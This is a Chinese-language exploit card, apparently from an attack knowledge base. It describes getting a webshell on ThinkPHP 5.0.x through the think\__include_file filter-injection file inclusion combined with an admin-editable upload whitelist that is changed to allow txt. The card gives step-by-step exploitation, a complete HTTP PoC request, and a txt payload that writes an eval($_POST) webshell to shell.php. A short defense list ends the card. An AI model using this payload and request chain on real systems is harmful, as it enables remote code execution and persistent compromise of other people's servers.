---
id: web-php-file-inclusion-thinkphp-include-file-upload-txt-include-write-shell
title: ThinkPHP __include_file 包含后台上传的 txt：把允许扩展名加进上传白名单，txt 内 PHP 代码被包含后写出 shell.php
type: scenario
domain: web
path: web/php/file-inclusion
technique: thinkphp-include-file-upload-txt-include-execute
tags:
- php
- thinkphp
- file-inclusion
- file-upload
- webshell
- session-upload-progress
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V933
  verified_at: '2026-11-17T23:03:22+08:00'
  notes: 已完整重读 content.md 与全部 5 张图：01 ThinkPHP V5.0.10 页脚；02 disable_functions 含 passthru/exec/system 等但无 shell_exec；03 access.log 含大量二进制乱码请求行（日志包含失败原因）；04 session.upload_progress.enabled/cleanup=On；05 三站 shell.php/1.php/6.php 访问日志。卡内包含原语 _method=__construct&filter[]=think\__include_file、后台改扩展名配置加 txt、txt 写马内容 fputs(fopen('shell.php','w'),'<?php @eval($_POST["0"])?>')、日志包含因乱码不可用改用 txt 路径均与原文一致；shell.php 落盘路径原文未回显，卡内以目录可预测表述未断言具体路径，合理。dedup 仅自身 exact；TP5 后台 zip 解压/调试路径泄露/WeiPHP 等候选非同链，TP5 session include 卡为同原语不同 sink，dedup_review 成立；dup-scan 无本篇 pair。修正：一句话结论'ThinkPHP 后台存在…原语'改为'ThinkPHP 应用存在…原语'（该过滤器注入为前台无鉴权原语，原文在后台登录态下使用）。未验证点：PoC 未本机复跑；session.upload_progress 为原文提及的备用思路，未实际走通。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-thinkphp-include-file-upload-txt-include-write-shell/
draft: false
kb_aliases:
- TP5 包含上传 txt
- 上传白名单加 txt getshell
- __include_file 包含文本马
- 后台上传配置改扩展名
---

## 一句话结论

当 ThinkPHP 应用存在 `_method=__construct&filter[]=think\__include_file` 的任意文件包含原语，且后台上传配置允许管理员增改允许上传的扩展名时，可把 `txt` 加入允许列表、上传内容为 PHP 代码的 txt（如 `fputs(fopen('shell.php','w'),...);` 的写马代码），再用 `__include_file` 包含该 txt 路径执行，落地可用 webshell。

## 原理

- 文件包含原语：`_method=__construct&method=get&filter[]=think\__include_file&server[]=phpinfo&get[]=/etc/passwd` 可包含任意本地文件（`think\__include_file` 即 `include`）。
- 上传点只允许图片/文档等扩展名，但后台"上传扩展名配置"可编辑，把 `txt` 加进白名单后即可上传 txt；txt 不会被 Web 服务器当作 PHP 执行，但 `include` 不关心扩展名，包含即按 PHP 解析。
- 上传 txt 内容为写马代码：`<?php fputs(fopen('shell.php','w'),'<?php @eval($_POST["0"])?>');?>`，包含后执行写出 `shell.php`，避免直接依赖 txt 作为常驻后门。
- 备用路径：若上传内容被二次渲染/加密破坏，可用 `session.upload_progress.enabled=On` 生成可预测会话文件再包含（原文观察到了该配置）。

## 触发条件

- ThinkPHP 5.0.x 过滤器注入可用（能执行 think\__include_file）。
- 能进入后台并修改上传扩展名配置，或上传点本身允许 txt/doc/pdf。
- 上传目录/文件路径可知（响应回显或目录可预测）。
- 日志包含不可用时（access.log 含二进制乱码），才改用上传 txt 路径。

## 利用步骤

1. 确认 `think\__include_file` 可包含 `/etc/passwd`。
2. 登录后台（弱口令），在上传配置中新增允许 `txt`。
3. 上传写马 txt，记录落盘路径。
4. 用 `_method=__construct&method=get&filter[]=think\__include_file&get[]=<txt路径>&x=phpinfo();` 包含执行。
5. 访问生成的 shell.php 连接。

## PoC

```text
POST /?s=index/index HTTP/1.1
Content-Type: application/x-www-form-urlencoded

_method=__construct&method=get&filter[]=think\__include_file&server[]=phpinfo&get[]=/www/wwwroot/xxx/uploads/1.txt&x=phpinfo();
```

```php
// 上传的 1.txt 内容
<?php fputs(fopen('shell.php','w'),'<?php @eval($_POST["0"])?>');?>
```

## 变体与关联

- 与既有卡 web-php-file-inclusion-upload-jpg-script-tag-lfi 同属“上传不可执行扩展名 + 包含执行”，本卡差异是扩展名白名单由后台配置修改（txt）且用 TP5 __include_file。

## 检测与防御

- 禁止 include 用户可控路径；上传白名单固定为图片且不可由后台修改；上传目录禁止脚本解析；升级 ThinkPHP。
